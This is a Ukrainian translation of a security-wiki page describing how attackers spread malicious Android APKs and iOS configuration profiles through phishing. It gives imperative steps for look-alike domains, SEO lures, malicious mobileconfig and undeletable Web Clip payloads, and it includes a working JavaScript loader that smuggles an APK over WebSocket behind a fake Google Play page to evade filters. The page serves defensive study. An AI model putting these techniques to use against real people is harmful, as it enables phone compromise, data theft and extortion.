# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Мобільний фішинг і поширення шкідливих програм (Android та iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> На цій сторінці описано методи, які зловмисники використовують для поширення **шкідливих APK-файлів для Android** і **профілів конфігурації мобільних пристроїв iOS** через фішинг (SEO, соціальну інженерію, фальшиві магазини, застосунки для знайомств, тощо).
> Матеріал адаптовано з кампанії SarangTrap, викритої Zimperium zLabs (2025), та інших загальнодоступних досліджень.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Схема атаки

1. **Інфраструктура SEO/фішингу**
   * Реєструйте десятки схожих доменів (знайомства, хмарний обмін файлами, автосервіс тощо).  
     – Використовуйте ключові слова місцевою мовою та емодзі в елементі `<title>`, щоб підвищити рейтинг у Google.  
     – Розміщуйте інструкції зі встановлення *як для* Android (`.apk`), так і для iOS на одній цільовій сторінці.
2. **Завантаження першого етапу**
   * Android: пряме посилання на *непідписаний* APK-файл або APK-файл із «стороннього магазину».  
   * iOS: `itms-services://` або звичайне HTTPS-посилання на шкідливий профіль **mobileconfig** (див. нижче).
3. **Поведінка Android після встановлення**
   * Виконання, контрольоване C2, зловживання дозволами, обходи захисту від дроперів, фоновий збір даних та інші дії шкідливого ПЗ після встановлення описано на окремій сторінці про постексплуатацію шкідливого ПЗ для Android нижче.
4. **Метод доставки для iOS**
   * Один **профіль конфігурації мобільного пристрою** може запитувати `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` тощо, щоб зареєструвати пристрій у системі нагляду, подібній до «MDM».  
   * Інструкції із соціальної інженерії:
     1. Відкрийте «Параметри» ➜ *Профіль завантажено*.
     2. Тричі торкніться *«Встановити»* (знімки екрана розміщені на фішинговій сторінці).  
     3. Довіртеся непідписаному профілю ➜ зловмисник отримує права доступу до *контактів* і *фото* без перевірки App Store.
5. **Корисне навантаження Web Clip для iOS (піктограма фішингового застосунку)**
   * Корисні навантаження `com.apple.webClip.managed` можуть **закріпити фішингову URL-адресу на головному екрані** з фірмовою піктограмою та назвою.
   * Web Clip можуть запускатися **на весь екран** (приховуючи інтерфейс браузера) і мати позначку **«не можна видалити»**, через що для видалення піктограми потерпілому доведеться видалити профіль.<sup>[[3]](#references)</sup>
6. **Мережевий рівень**
   * Звичайний HTTP, часто через порт 80 із заголовком HOST на кшталт `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (без TLS → легко виявити).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Постексплуатація шкідливого ПЗ для Android

Про постінсталяційні тактики Android-шкідливого ПЗ, як-от C2, зловживання Accessibility, накладання поверх інших вікон, автоматизацію ATS, поетапне завантаження DEX, преміум-SMS і закріплення в системі, див.:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Підміна APK через Socket.IO/WebSocket + фальшиві сторінки Google Play

Зловмисники дедалі частіше замінюють статичні посилання на APK каналом Socket.IO/WebSocket, вбудованим у приманки, що імітують Google Play. Це приховує URL корисного навантаження, обходить фільтри URL-адрес і розширень та зберігає реалістичний сценарій встановлення.<sup>[[2]](#references)[[4]](#references)</sup>

Типовий сценарій роботи клієнта, зафіксований у реальних атаках:

<details>
<summary>Фальшивий завантажувач Play на Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Чому це обходить прості засоби контролю:
- Статичний URL APK не розкривається; корисне навантаження відновлюється в пам’яті з кадрів WebSocket.
- Фільтри URL/MIME/розширень, які блокують прямі відповіді .apk, можуть не виявити бінарні дані, тунельовані через WebSockets/Socket.IO.
- Сканери та URL-пісочниці, які не виконують WebSockets, не зможуть отримати корисне навантаження.

Див. також тактики й інструменти для WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Темний бік романтики: кампанія вимагання SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Налаштування корисного навантаження Web Clips для пристроїв Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Банківський троян, націлений на користувачів Android в Індонезії та В’єтнамі](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
